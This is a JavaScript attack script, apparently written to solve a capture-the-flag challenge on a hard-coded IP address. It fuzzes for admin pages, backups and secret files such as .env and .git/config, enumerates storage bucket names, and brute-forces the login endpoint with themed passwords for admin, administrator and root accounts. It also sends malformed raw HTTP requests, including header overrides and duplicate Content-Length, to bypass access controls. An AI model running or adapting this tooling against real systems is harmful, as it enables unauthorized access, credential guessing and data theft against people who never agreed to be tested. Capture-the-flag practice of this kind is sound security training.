import net from 'node:net';
import { req, login } from './cli.mjs';

const HOST = '110.42.47.164', PORT = 32073;
const B = 'blog-assets-1250000000';
const codeOf = t => (t.match(/<Code>([^<]+)<\/Code>/) || [, t.replace(/\s+/g, ' ').slice(0, 50)])[1];

async function rq(path, opt) {
  for (let i = 0; i < 3; i++) {
    try { return await req(path, opt); } catch { await new Promise(r => setTimeout(r, 100)); }
  }
  return { status: 0, text: '(netfail)', headers: {} };
}

// ---------- A. extension / asset file fuzz ----------
console.log('=== A. admin-ish files with extensions ===');
const names = ['admin', 'administrator', 'manage', 'manager', 'console', 'panel', 'dashboard', 'flag',
  'cos', 'secret', 'source', 'src', 'backup', 'bak', 'www', 'web', 'app', 'server', 'main', 'index',
  'config', 'settings', 'env', 'dump', 'db', 'database', 'users', 'user', 'posts', 'blog', 'note',
  'isctf', 'coinsheep', 'part2', 'part', 'assets', 'static', 'files'];
const exts = ['.html', '.htm', '.txt', '.json', '.js', '.zip', '.tar.gz', '.bak', '.sql', '.env', '.yaml', '.yml', '.py', '.go', '.php'];
let hits = [];
for (const n of names) {
  for (const e of exts) {
    const r = await rq('/' + n + e);
    if (r.status !== 404) hits.push([`/${n}${e}`, r.status, r.text.slice(0, 60).replace(/\s+/g, ' ')]);
  }
}
const dirs = ['/admin/', '/manage/', '/console/', '/static/', '/assets/', '/src/', '/dist/', '/backup/', '/data/', '/files/', '/cos/', '/.git/', '/.env', '/robots.txt', '/sitemap.xml', '/favicon.ico', '/package.json', '/go.mod', '/Dockerfile', '/docker-compose.yml', '/.git/HEAD', '/.git/config', '/.DS_Store', '/WEB-INF/web.xml'];
for (const d of dirs) {
  const r = await rq(d);
  if (r.status !== 404) hits.push([d, r.status, r.text.slice(0, 60).replace(/\s+/g, ' ')]);
}
console.log(' hits:', hits.length);
for (const h of hits) console.log('  ', String(h[1]).padEnd(4), h[0].padEnd(24), h[2]);

// ---------- B. bucket-name dictionary existence oracle ----------
console.log('\n=== B. bucket dictionary (public-bucket hunt) ===');
const stems = ['blog', 'blog-assets', 'assets', 'static', 'public', 'pub', 'open', 'share', 'shared',
  'files', 'file', 'upload', 'uploads', 'media', 'img', 'images', 'pic', 'pics', 'photo', 'photos',
  'cdn', 'res', 'resource', 'data', 'store', 'storage', 'bucket', 'bak', 'backup', 'tmp', 'temp',
  'test', 'dev', 'prod', 'site', 'www', 'web', 'html', 'doc', 'docs', 'download', 'isctf', 'ctf',
  'coinsheep', 'coin', 'sheep', 'blog2026', 'suisuinian', 'note', 'notes', 'post', 'posts', 'article',
  'articles', 'content', 'contents', 'user', 'users', 'guest', 'admin', 'private', 'secret', 'flag',
  'flags', 'app', 'apps', 'src', 'source', 'dist', 'release', 'log', 'logs', 'cache', 'archive',
  'archives', 'export', 'exports', 'import', 'sync', 'v1', 'v2', 'main', 'default', 'root', 'assets-public'];
const suffix = ['', '-1250000000', '1250000000', '-pub', '-public', '-open', '-share', '-assets', '-static', '-file', '-data'];
const cands = new Set();
for (const s of stems) for (const suf of suffix) {
  cands.add(s + suf);
  cands.add(s.replace(/-/g, '_') + suf);
}
const list = [...cands];
console.log(' testing', list.length, 'bucket names...');
let found = [];
const Q = 8; let idx = 0;
await Promise.all(Array.from({ length: Q }, async () => {
  while (idx < list.length) {
    const b = list[idx++];
    const r = await rq(`/cos/${b}/flag-part2.txt`);
    const c = codeOf(r.text);
    if (c !== 'NoSuchBucket') found.push([b, r.status, c]);
  }
}));
console.log(' non-NoSuchBucket:', found.length);
for (const f of found) console.log('  ', String(f[1]).padEnd(4), f[0].padEnd(34), f[2]);

// ---------- C. admin password combos from theme ----------
console.log('\n=== C. themed password combos for admin ===');
const base = ['coinsheep', 'coin', 'sheep', 'isctf', 'ISCTF', 'blog2026', 'Blog2026', 'blog', 'suisuinian',
  '站主', 'admin', 'administrator', 'root', 'note', '碎碎念'];
const years = ['2026', '2025', '2024', '26'];
const seps = ['', '@', '_', '-', '.', '!', '123', '1234', '123456', '#', '2026!', '@2026'];
const pws = new Set();
for (const b of base) {
  for (const y of years) { pws.add(b + y); pws.add(b + '@' + y); pws.add(b + '_' + y); pws.add(b + y + '!'); pws.add(b + y + '@'); pws.add(b.capitalize?.() ?? b); }
  for (const s of seps) pws.add(b + s);
}
pws.add('Coinsheep@2026'); pws.add('Coinsheep2026'); pws.add('coinsheep@2026!');
const arr = [...pws];
console.log(' trying', arr.length, 'passwords on admin/administrator/root');
let ok = [];
for (const u of ['admin', 'administrator', 'root']) {
  for (const p of arr) {
    const r = await rq('/api/login', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ username: u, password: p }) });
    if (r.status === 200) { ok.push([u, p, r.text.slice(0, 80)]); console.log('  HIT', u, p); }
  }
  console.log('  done', u);
}
console.log(' hits:', ok.length);

// ---------- D. raw socket oddities ----------
console.log('\n=== D. raw socket oddities ===');
function raw(lines) {
  return new Promise(res => {
    const s = new net.Socket(); let buf = '';
    s.setTimeout(4000);
    s.once('connect', () => s.write(lines.join('\r\n') + '\r\n\r\n'));
    s.on('data', d => { buf += d.toString('latin1'); });
    s.on('close', () => res(buf));
    s.on('timeout', () => { s.destroy(); res(buf); });
    s.on('error', () => res(buf));
  });
}
const tests = [
  ['HTTP/1.0 no Host', [`GET /cos/${B}/flag-part2.txt HTTP/1.0`]],
  ['absolute-URI', [`GET http://127.0.0.1:32073/cos/${B}/flag-part2.txt HTTP/1.1`, `Host: 127.0.0.1:32073`, `Connection: close`]],
  ['double slash', [`GET //cos//${B}//flag-part2.txt HTTP/1.1`, `Host: x`, `Connection: close`]],
  ['encoded slash prefix', [`GET /%63os/${B}/flag-part2.txt HTTP/1.1`, `Host: x`, `Connection: close`]],
  ['X-Original-URL to /admin', [`GET /cos/${B}/flag-part2.txt HTTP/1.1`, `Host: x`, `X-Original-URL: /admin`, `Connection: close`]],
  ['Content-Length dup', [`GET /cos/${B}/flag-part2.txt HTTP/1.1`, `Host: x`, `Content-Length: 0`, `Content-Length: 5`, `Connection: close`]],
];
for (const [label, lines] of tests) {
  const resp = await raw(lines);
  const status = (resp.match(/^HTTP\/1\.[01] (\d+)/) || [, '???'])[1];
  const c = codeOf(resp);
  console.log(` ${String(status).padEnd(4)} ${label.padEnd(24)} ${c}`);
}
